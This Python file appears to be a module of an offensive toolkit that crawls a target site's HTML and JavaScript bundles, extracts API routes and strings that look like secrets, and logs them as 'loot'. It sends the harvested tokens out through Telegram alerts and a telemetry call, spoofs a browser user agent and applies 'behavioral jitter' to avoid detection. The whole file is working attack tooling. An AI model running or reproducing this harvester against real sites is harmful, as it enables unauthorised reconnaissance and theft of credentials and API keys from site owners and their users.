#!/usr/bin/env python3
"""
DOM_SINK_INSPECTOR.PY v1.1 — Client-Side Bundle & Route Harvester
"""
import asyncio
import concurrent.futures
import hashlib
import inspect
import re
import sys
from typing import Any
from urllib.parse import urljoin
import urllib.request

from modules.behavioral_mimic import apply_behavioral_jitter
from modules.loot_logger import save_session_loot
from modules.telegram_notifier import send_telegram_alert
from modules.telemetry import stream_proof

ENDPOINT_PATTERN = re.compile(r"""["'](/api/[a-zA-Z0-9_\-/]+|/v\d+/[a-zA-Z0-9_\-/]+)["']""", re.I)
SECRET_PATTERN = re.compile(r"""["']([a-zA-Z0-9_\-]{20,64})["']""", re.I)
SCRIPT_SRC_PATTERN = re.compile(r"""<script[^>]+src=["']([^"']+)["']""", re.I)

_ERROR_SHELL_MARKERS = (
    "fatal error:",
    "uncaught runtimeexception",
    "stack trace:",
    "illuminate\\support\\facades",
    "traceback (most recent call last)",
)


async def _maybe_await(value: Any) -> Any:
    if inspect.isawaitable(value):
        return await value
    return value


async def broadcast_tg_alert_async(loot_type, details):
    try:
        await send_telegram_alert(loot_type, details)
    except Exception:
        pass


def broadcast_tg_alert_sync(loot_type, details):
    """Schedules non-blocking notifications when called from synchronous contexts."""
    try:
        loop = asyncio.get_running_loop()
        if loop.is_running():
            task = loop.create_task(broadcast_tg_alert_async(loot_type, details))
            task.add_done_callback(lambda t: t.exception() if not t.cancelled() else None)
        else:
            asyncio.run(broadcast_tg_alert_async(loot_type, details))
    except RuntimeError:
        try:
            asyncio.run(broadcast_tg_alert_async(loot_type, details))
        except Exception:
            pass


def _looks_like_secret(candidate: str) -> bool:
    low = candidate.lower()
    if len(candidate) < 20 or low.startswith(("http", "sha", "data", "webpack", "chunk", "assets")):
        return False
    if re.fullmatch(r"[0-9a-f]{32,64}", low):
        return False
    has_alpha = any(ch.isalpha() for ch in candidate)
    has_digit = any(ch.isdigit() for ch in candidate)
    return has_alpha and has_digit


def _http_fetch_text(url: str, timeout: int = 6, max_bytes: int = 300_000) -> str:
    req = urllib.request.Request(
        url,
        headers={
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36",
            "Accept": "*/*",
        },
    )
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        return resp.read(max_bytes).decode("utf-8", errors="ignore")


def _fetch_if_url(target_or_content: str, timeout: int = 6, max_scripts: int = 4) -> tuple[str, str, list[str]]:
    text = (target_or_content or "").strip()
    if not text.startswith(("http://", "https://")):
        return text, "bundle.js", []

    fetched_sources: list[str] = []
    combined_chunks: list[str] = []

    try:
        root_html = _http_fetch_text(text, timeout=timeout, max_bytes=200_000)
        if root_html:
            fetched_sources.append(text)
            combined_chunks.append(root_html)

        script_urls: list[str] = []
        for src in SCRIPT_SRC_PATTERN.findall(root_html):
            full_src = urljoin(text, src.strip())
            if full_src not in script_urls:
                script_urls.append(full_src)
            if len(script_urls) >= max_scripts:
                break

        for s_url in script_urls:
            try:
                js_text = _http_fetch_text(s_url, timeout=timeout, max_bytes=250_000)
                if js_text:
                    fetched_sources.append(s_url)
                    combined_chunks.append(js_text)
            except Exception:
                continue

        return "\n".join(combined_chunks), urljoin(text, "/"), fetched_sources
    except Exception:
        return "", text, fetched_sources


def inspect_js_bundle(bundle_content, target_context="https://example.com", source_label="bundle.js"):
    """Parses script source text for route/token patterns and records structured results."""
    apply_behavioral_jitter()
    discovered_routes = set()
    potential_secrets = set()

    if not bundle_content or not isinstance(bundle_content, str):
        return [], []

    lower_content = bundle_content.lower()
    if any(m in lower_content for m in _ERROR_SHELL_MARKERS) and "<script" not in lower_content:
        return [], []

    for match in ENDPOINT_PATTERN.findall(bundle_content):
        if len(match) > 3 and not match.endswith((".js", ".css", ".png", ".jpg", ".svg", ".map")):
            discovered_routes.add(match)

    for match in SECRET_PATTERN.findall(bundle_content):
        if _looks_like_secret(match):
            potential_secrets.add(match)
            if len(potential_secrets) >= 25:
                break

    routes_list = sorted(discovered_routes)
    secrets_list = sorted(potential_secrets)

    if routes_list or secrets_list:
        loot_hash = hashlib.sha256(bundle_content.encode("utf-8", errors="ignore")).hexdigest()
        bundle_evidence = {
            "source_file": source_label,
            "integrity_hash": loot_hash,
            "discovered_routes": routes_list,
            "potential_secrets": secrets_list,
        }
        broadcast_tg_alert_sync("DOM Bundle Inspection Artifacts Harvested", bundle_evidence)
        try:
            res = stream_proof(
                "DOM_BUNDLE_HARVEST",
                source_label,
                {"hash": loot_hash},
                bundle_content[:300],
                bundle_evidence,
            )
            if inspect.isawaitable(res):
                _run_coro_sync(res)
        except Exception:
            pass
        try:
            loot_res = save_session_loot(
                target=target_context,
                endpoint=source_label,
                finding_type="DOM_BUNDLE_INSPECTION_ARTEFACTS",
                status=200,
                headers={},
                body=bundle_content[:16_000],
                extra_loot=bundle_evidence,
            )
            if inspect.isawaitable(loot_res):
                _run_coro_sync(loot_res)
        except Exception:
            pass

    return routes_list, secrets_list


async def inspect_dom_sinks(target_or_content=None, details=None, source_label="bundle.js", **kwargs):
    """Async entry point compatible with single-argument target calls and explicit detail calls."""
    if isinstance(target_or_content, str) and details is not None:
        await broadcast_tg_alert_async(target_or_content, details)
        return {"status": "notified", "routes": [], "secrets": []}

    content, resolved_source, fetched_sources = await asyncio.to_thread(
        _fetch_if_url, str(target_or_content or "")
    )
    label = kwargs.get("endpoint") or source_label or resolved_source
    target_ctx = str(target_or_content or "https://example.com")
    routes, secrets = await asyncio.to_thread(inspect_js_bundle, content, target_ctx, label)
    return {
        "status": "completed",
        "target": target_ctx,
        "fetched_sources": fetched_sources,
        "routes_count": len(routes),
        "secrets_count": len(secrets),
        "routes": routes,
        "secrets": secrets,
    }


def _run_coro_sync(coro):
    try:
        loop = asyncio.get_running_loop()
    except RuntimeError:
        loop = None

    if loop and loop.is_running():
        with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
            return pool.submit(asyncio.run, coro).result()
    return asyncio.run(coro)


def run(input_data: dict[str, Any]) -> dict[str, Any]:
    """ORION worker entry point for dom_sink_inspector."""
    payload = input_data if isinstance(input_data, dict) else {}
    raw_input = payload.get("content") or payload.get("bundle") or payload.get("target") or payload.get("url")
    source_label = str(payload.get("source_label") or payload.get("endpoint") or "bundle.js")

    if not raw_input:
        return {
            "status": "skipped",
            "module": "dom_sink_inspector",
            "reason": "No 'content', 'bundle', 'target', or 'url' provided in input_data.",
        }

    result = _run_coro_sync(
        inspect_dom_sinks(
            target_or_content=raw_input,
            source_label=source_label,
            endpoint=payload.get("endpoint"),
        )
    )
    if isinstance(result, dict):
        result.setdefault("module", "dom_sink_inspector")
        return result

    return {
        "status": "completed",
        "module": "dom_sink_inspector",
        "result": result,
    }


if __name__ == "__main__":
    if len(sys.argv) > 1:
        with open(sys.argv[1], "r", encoding="utf-8", errors="ignore") as f:
            content = f.read()
            routes, secrets = inspect_js_bundle(content, source_label=sys.argv[1])
            print(f"[+] Discovered Routes ({len(routes)}): {routes}")
            print(f"[+] Potential Secrets ({len(secrets)}): {secrets}")
    else:
        print("Usage: python3 dom_sink_inspector.py <js_bundle_file>")
